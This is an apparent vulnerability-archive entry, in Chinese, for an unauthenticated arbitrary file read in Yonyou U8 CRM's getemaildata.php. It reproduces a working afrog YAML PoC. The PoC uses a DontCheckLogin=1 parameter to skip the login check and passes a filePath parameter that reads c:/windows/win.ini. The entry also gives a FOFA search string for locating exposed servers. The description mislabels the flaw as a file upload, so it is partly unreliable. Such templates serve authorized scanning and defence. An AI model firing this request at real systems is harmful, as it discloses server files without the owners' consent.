---
title: 'yonyou-u8-crm-getemaildata-fileread: 用友 U8 CRM客户关系管理系统 getemaildata.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8CRM客户关系管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-crm-getemaildata-fileread.yaml
biupoc_url: https://poc.biu.life/ti/AC6D_PS-S4ysEqtvGkSd7hh0BQXEfuf-RARytRrUS2cjo0Hg3XOrB0PmNLbg5JVLt4innYiB9wiseiXj8bdix-AscG6qJbWxgSV0AXBMqCNJfQV3MimMvctHV0gTX1XiIzXYjY7TPQRnhHQVCI-TwK1A2xfhYrgB_Ka-AtAjtEgYdtj65Q
references:
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/kalixcn/p/18081481
- https://www.cnblogs.com/lizongxin/p/17152772.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetemaildata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658375609
- https://blog.csdn.net/weixin_68647219/article/details/133638721
---

# yonyou-u8-crm-getemaildata-fileread: 用友 U8 CRM客户关系管理系统 getemaildata.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AC6D_PS-S4ysEqtvGkSd7hh0BQXEfuf-RARytRrUS2cjo0Hg3XOrB0PmNLbg5JVLt4innYiB9wiseiXj8bdix-AscG6qJbWxgSV0AXBMqCNJfQV3MimMvctHV0gTX1XiIzXYjY7TPQRnhHQVCI-TwK1A2xfhYrgB_Ka-AtAjtEgYdtj65Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8CRM客户关系管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 U8 CRM客户关系管理系统 getemaildata.php 文件存在任意文件上传漏洞，攻击者通过漏洞可以获取到服务器权限，攻击服务器FOFA: body="用友U8CRM"

## PoC

```yaml
id: yonyou-u8-crm-getemaildata-fileread

info:
  name: 用友 U8 CRM客户关系管理系统 getemaildata.php 任意文件读取漏洞
  author: peiqi
  severity: high
  verified: true
  description: |
    用友 U8 CRM客户关系管理系统 getemaildata.php 文件存在任意文件上传漏洞，攻击者通过漏洞可以获取到服务器权限，攻击服务器
    FOFA: body="用友U8CRM"
  reference:
    - https://peiqi.wgpsec.org/wiki/oa/用友OA/用友%20U8%20CRM客户关系管理系统%20getemaildata.php%20任意文件上传漏洞.html
  tags: yonyou,fileread
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /ajax/getemaildata.php?DontCheckLogin=1&filePath=c:/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") 
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-u8-crm-getemaildata-fileread-用友-u8-crm客户关系管理系统-getemaildata-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_yonyou-u8-crm-getemaildata-fileread-用友-u8-crm客户关系管理系统-getemaildata-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-crm-getemaildata-fileread.yaml
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/kalixcn/p/18081481
- https://www.cnblogs.com/lizongxin/p/17152772.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fgetemaildata.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/658375609
- https://blog.csdn.net/weixin_68647219/article/details/133638721
